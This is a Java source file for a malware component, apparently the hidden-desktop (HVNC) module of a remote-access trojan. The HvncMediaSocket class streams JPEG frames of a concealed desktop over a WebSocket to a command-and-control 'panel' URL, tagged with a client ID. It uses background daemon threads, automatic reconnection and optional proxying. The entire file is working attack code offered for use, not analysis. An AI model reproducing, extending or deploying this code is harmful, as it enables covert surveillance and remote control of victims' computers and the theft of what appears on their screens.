package dev.jbootstrap.payload.hvnc;

import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.WebSocket;
import java.nio.ByteBuffer;
import java.time.Duration;
import java.util.concurrent.CompletableFuture;
import java.util.concurrent.CompletionStage;
import java.util.concurrent.LinkedBlockingQueue;
import java.util.concurrent.TimeUnit;
import java.util.concurrent.atomic.AtomicLong;
import java.util.concurrent.atomic.AtomicReference;

import dev.jbootstrap.payload.api.ApiConfig;
import dev.jbootstrap.payload.api.DevLog;
import dev.jbootstrap.payload.api.HttpProxy;

/** WebSocket media uplink for HVNC hidden desktop stream. */
public final class HvncMediaSocket {

    private static final AtomicReference<HvncMediaSocket> INST = new AtomicReference<>();

    private final String clientId;
    private final HttpClient http = buildHttp();

    private static HttpClient buildHttp() {
        HttpClient.Builder b = HttpClient.newBuilder().connectTimeout(Duration.ofSeconds(10));
        HttpProxy.apply(b);
        return b.build();
    }
    private volatile WebSocket ws;
    private volatile boolean running;
    private final LinkedBlockingQueue<byte[]> outQueue = new LinkedBlockingQueue<>(3);
    private final AtomicLong sentOk = new AtomicLong();
    private final java.util.concurrent.atomic.AtomicBoolean sending = new java.util.concurrent.atomic.AtomicBoolean(false);

    private HvncMediaSocket(String clientId) {
        this.clientId = clientId;
    }

    public static HvncMediaSocket start(String clientId) {
        HvncMediaSocket old = INST.getAndSet(null);
        if (old != null) {
            old.stop();
        }
        HvncMediaSocket s = new HvncMediaSocket(clientId);
        INST.set(s);
        s.running = true;
        Thread connect = new Thread(s::loop, "hvnc-ws");
        connect.setDaemon(true);
        connect.start();
        Thread sender = new Thread(s::senderLoop, "hvnc-ws-send");
        sender.setDaemon(true);
        sender.start();
        return s;
    }

    public static void stopGlobal() {
        HvncMediaSocket s = INST.getAndSet(null);
        if (s != null) {
            s.stop();
        }
    }

    public boolean isOpen() {
        WebSocket w = ws;
        return w != null && !w.isOutputClosed();
    }

    public void stop() {
        running = false;
        outQueue.clear();
        WebSocket w = ws;
        ws = null;
        if (w != null) {
            try {
                w.sendClose(WebSocket.NORMAL_CLOSURE, "bye").orTimeout(2, TimeUnit.SECONDS);
            } catch (Exception ignored) {
                /* ignore */
            }
        }
    }

    private void loop() {
        String base = ApiConfig.baseUrl();
        if (base != null && base.trim().toLowerCase().startsWith("https://")) {
            DevLog.info("hvnc-ws", "skip WebSocket (https panel) — using HTTP media upload");
            while (running) {
                try {
                    Thread.sleep(60_000);
                } catch (InterruptedException e) {
                    Thread.currentThread().interrupt();
                    break;
                }
            }
            return;
        }
        while (running) {
            try {
                connect();
                while (running && ws != null && !ws.isOutputClosed()) {
                    Thread.sleep(500);
                }
            } catch (InterruptedException e) {
                Thread.currentThread().interrupt();
                break;
            } catch (Exception e) {
                DevLog.warn("hvnc-ws", "connect: " + e.getMessage());
            }
            ws = null;
            if (running) {
                try {
                    Thread.sleep(1500);
                } catch (InterruptedException e) {
                    Thread.currentThread().interrupt();
                    break;
                }
            }
        }
    }

    private void senderLoop() {
        while (running) {
            try {
                byte[] packet = outQueue.poll(200, TimeUnit.MILLISECONDS);
                if (packet == null) {
                    continue;
                }
                WebSocket w = ws;
                if (w == null || w.isOutputClosed()) {
                    continue;
                }
                if (!sending.compareAndSet(false, true)) {
                    // Previous send still in flight — drop this packet
                    continue;
                }
                try {
                    w.sendBinary(ByteBuffer.wrap(packet), true)
                            .orTimeout(3, TimeUnit.SECONDS)
                            .whenComplete((r, err) -> sending.set(false))
                            .join();
                    long n = sentOk.incrementAndGet();
                    if (n == 1 || n % 30 == 0) {
                        DevLog.info("hvnc-ws", "sent packets=" + n);
                    }
                } catch (Exception e) {
                    sending.set(false);
                    DevLog.warn("hvnc-ws", "send: " + e.getMessage());
                    ws = null; // force reconnect
                }
            } catch (InterruptedException e) {
                Thread.currentThread().interrupt();
                break;
            } catch (Exception e) {
                sending.set(false);
                DevLog.warn("hvnc-ws", "send: " + e.getMessage());
            }
        }
    }

    private void connect() throws Exception {
        if (!ApiConfig.isConfigured()) {
            return;
        }
        String base = ApiConfig.baseUrl().replaceAll("/+$", "");
        String wsUrl = base.replaceFirst("^http", "ws") + "/api/v1/hvnc/ws?clientId="
                + java.net.URLEncoder.encode(clientId, java.nio.charset.StandardCharsets.UTF_8);
        DevLog.info("hvnc-ws", "connecting " + wsUrl);
        CompletableFuture<WebSocket> fut = http.newWebSocketBuilder()
                .connectTimeout(Duration.ofSeconds(15))
                .buildAsync(URI.create(wsUrl), new WebSocket.Listener() {
                    @Override
                    public void onOpen(WebSocket webSocket) {
                        DevLog.info("hvnc-ws", "open");
                        webSocket.request(1);
                    }

                    @Override
                    public CompletionStage<?> onClose(WebSocket webSocket, int statusCode, String reason) {
                        if (ws == webSocket) {
                            ws = null;
                        }
                        return null;
                    }

                    @Override
                    public void onError(WebSocket webSocket, Throwable error) {
                        DevLog.error("hvnc-ws", error.getMessage());
                        if (ws == webSocket) {
                            ws = null;
                        }
                    }
                });
        ws = fut.get(20, TimeUnit.SECONDS);
    }

    public boolean sendVideo(byte[] jpeg, int width, int height) {
        if (jpeg == null || !isOpen()) {
            return false;
        }
        byte[] packet = new byte[1 + 4 + jpeg.length];
        packet[0] = 1;
        packet[1] = (byte) ((width >> 8) & 0xff);
        packet[2] = (byte) (width & 0xff);
        packet[3] = (byte) ((height >> 8) & 0xff);
        packet[4] = (byte) (height & 0xff);
        System.arraycopy(jpeg, 0, packet, 5, jpeg.length);
        if (outQueue.offer(packet)) {
            return true;
        }
        outQueue.poll();
        return outQueue.offer(packet);
    }
}
